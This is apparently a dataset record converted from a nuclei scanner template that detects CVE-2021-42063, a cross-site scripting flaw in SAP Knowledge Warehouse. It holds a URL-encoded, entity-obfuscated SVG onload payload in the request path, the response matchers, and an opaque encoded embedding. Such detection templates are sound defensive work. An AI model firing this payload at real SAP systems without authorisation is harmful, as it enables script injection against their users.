# Slot: dede9817d2cd1e1d
## Domain
security/nuclei/medium

## Invariant
SAP Knowledge Warehouse <=7.5.0 - Cross-Site Scripting

## Context
tags: cve2021, cve, sap, xss, seclists, packetstorm, vkev, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2021/CVE-2021-42063.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/SAPIrExtHelp/random/SAPIrExtHelp/random/%22%3e%3c%53%56%47%20%4f%4e%4c%4f%41%44%3d%26%23%39%37%26%23%31%30%38%26%23%31%30%31%26%23%31%31%34%26%23%31%31%36%28%26%23%78%36%34%26%23%78%36%66%26%23%78%36%33%26%23%78%37%35%26%23%78%36%64%26%23%78%36%35%26%23%78%36%65%26%23%78%37%34%26%23%78%32%65%26%23%78%36%34%26%23%78%36%66%26%23%78%36%64%26%23%78%36%31%26%23%78%36%39%26%23%78%36%65%29%3e.asp']

## Gate
- word part=body values=['<SVG ONLOAD=&#97&#108&#101&#114&#116(&#X64&#X6F&#X63&#X75&#X6D&#X65&#X6E&#X74&#X2E&#X64&#X6F&#X6D&#X61&#X69&#X6E)>', 'SAPIKS2'] cond=and
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
8twC+yH2/gf7Cgn6DQIBCPgLCQUMBPzo8v8C5vnKAvD7BQgE/wYMChAJ8gP/3wMFAPkE9fYL//ASCPQBDP3HHgYR9fb6Cf8D9hgIDAT1/PzxBQkA/AH+Fxz5Bf8mAeICGvbzf/H98/cTAO/m9wAE/RznC+gGCwMFCQYQ/w8PARrvFQIK+QYJAgUCFQIBBQ3x/Rf6EfPrCRD1//sOFAX+DQn3+zAF0PkK//Tw/wfy8+0EBf4O//PxHw8E+QANCer0AQQPDQP3DOYgGAID1PP78gQL/v4L/d4I9xsRAO4R8pH+9wToAvvy8AcfFfvbAfUS5vgG//j57Qn4MwYE8QEHENQR+wYNAAjyAwHaB/MF9wn0+wr9GgH19PkDBQ796/MO8wPzHfX8KvX/AgzuAPYOCfkP/gQO/vwi/PTt9PwXBqkABgf7/wzh5wL9FPrz/RIm9AwA/QA+FgAE7RIHAvP+GQwHEAUJE/bw9O/5/PQP6hP2AQPt/xcT/efx+QflBg7x

## Metadata
- source: marked
- severity: medium
